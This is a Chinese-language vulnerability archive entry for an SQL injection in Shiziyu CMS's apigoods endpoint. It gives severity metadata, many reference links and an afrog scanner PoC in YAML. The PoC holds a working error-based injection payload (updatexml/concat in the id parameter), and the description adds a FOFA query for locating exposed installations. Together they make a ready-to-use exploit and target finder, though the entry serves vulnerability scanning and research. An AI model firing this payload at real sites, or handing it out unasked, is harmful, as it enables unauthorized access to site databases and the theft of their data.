---
title: 'shiziyu-cms-apigood-controller-sql-injection: 狮子鱼CMS ApigoodController.class.php SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 狮子鱼CMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/shiziyu-cms-apigood-controller-sql-injection.yaml
biupoc_url: https://poc.biu.life/ti/OSBdIhLVSqQsruTmPThemMxKB2MA-0NnG_55OEFRXRBBPTFbDuHRqNuLWTSWccYkEDt9N0KCYMhCvgIJ3dlr9KNHDa5zNbr9FB1TuTCbCwBf-z8DxSdON0xhZlM-4Ovwh34zQTONgPbR85AHgEqyGJthIp7S
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/cms/%E7%8B%AE%E5%AD%90%E9%B1%BCCMS-ApigoodController.class.php-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/wgpsec/peiqi-wiki/blob/master/PeiQi_Wiki/CMS%E6%BC%8F%E6%B4%9E/%E7%8B%AE%E5%AD%90%E9%B1%BCCMS/README.md
- https://peiqi.wgpsec.org/wiki/cms/%E7%8B%AE%E5%AD%90%E9%B1%BCCMS/%E7%8B%AE%E5%AD%90%E9%B1%BCCMS%20ApigoodController.class.php%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
- https://avd.aliyun.com/detail?id=AVD-2021-4328
- https://vuldb.com/zh/?id.222223
- https://www.saury.net/1027.html
- https://github.com/MY0723/goby-poc/blob/goby-poc/ShiziyuCms_ApigoodsController.class.php_SQL_injection.go.json
- https://blog.csdn.net/weixin_42633229/article/details/117070546
- https://peiqi.wgpsec.org/wiki/cms/%E7%8B%AE%E5%AD%90%E9%B1%BCCMS/%E7%8B%AE%E5%AD%90%E9%B1%BCCMS%20ApiController.class.php%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
---

# shiziyu-cms-apigood-controller-sql-injection: 狮子鱼CMS ApigoodController.class.php SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/OSBdIhLVSqQsruTmPThemMxKB2MA-0NnG_55OEFRXRBBPTFbDuHRqNuLWTSWccYkEDt9N0KCYMhCvgIJ3dlr9KNHDa5zNbr9FB1TuTCbCwBf-z8DxSdON0xhZlM-4Ovwh34zQTONgPbR85AHgEqyGJthIp7S) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：狮子鱼CMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

狮子鱼CMS ApiController.class.php 参数过滤存在不严谨，导致SQL注入漏洞fofa-query: "/seller.php?s=/Public/login"

## PoC

```yaml
id: shiziyu-cms-apigood-controller-sql-injection

info:
  name: 狮子鱼CMS ApigoodController.class.php SQL注入漏洞
  author: daffainfo
  severity: critical
  description: |
    狮子鱼CMS ApiController.class.php 参数过滤存在不严谨，导致SQL注入漏洞
    fofa-query: "/seller.php?s=/Public/login"
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/CMS%E6%BC%8F%E6%B4%9E/%E7%8B%AE%E5%AD%90%E9%B1%BCCMS%20ApigoodController.class.php%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
    
set:
  rand: randomInt(200000000, 210000000)
rules:
  r0:
    request:
      method: GET
      path: /index.php?s=apigoods/get_goods_detail&id=1%20and%20updatexml(1,concat(0x7e,md5({{rand}}),0x7e),1)
    expression:  response.status == 404 && response.body.bcontains(bytes(substr(md5(string(rand)), 0, 31)))
expression: r0()
```

独立文件：[`pocs/2025/2025_shiziyu-cms-apigood-controller-sql-injection-狮子鱼cms-apigoodcontroller-class-php-sql注入漏洞.yaml`](../../pocs/2025/2025_shiziyu-cms-apigood-controller-sql-injection-狮子鱼cms-apigoodcontroller-class-php-sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/shiziyu-cms-apigood-controller-sql-injection.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/cms/%E7%8B%AE%E5%AD%90%E9%B1%BCCMS-ApigoodController.class.php-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/wgpsec/peiqi-wiki/blob/master/PeiQi_Wiki/CMS%E6%BC%8F%E6%B4%9E/%E7%8B%AE%E5%AD%90%E9%B1%BCCMS/README.md
- https://peiqi.wgpsec.org/wiki/cms/%E7%8B%AE%E5%AD%90%E9%B1%BCCMS/%E7%8B%AE%E5%AD%90%E9%B1%BCCMS%20ApigoodController.class.php%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
- https://avd.aliyun.com/detail?id=AVD-2021-4328
- https://vuldb.com/zh/?id.222223
- https://www.saury.net/1027.html
- https://github.com/MY0723/goby-poc/blob/goby-poc/ShiziyuCms_ApigoodsController.class.php_SQL_injection.go.json
- https://blog.csdn.net/weixin_42633229/article/details/117070546
- https://peiqi.wgpsec.org/wiki/cms/%E7%8B%AE%E5%AD%90%E9%B1%BCCMS/%E7%8B%AE%E5%AD%90%E9%B1%BCCMS%20ApiController.class.php%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
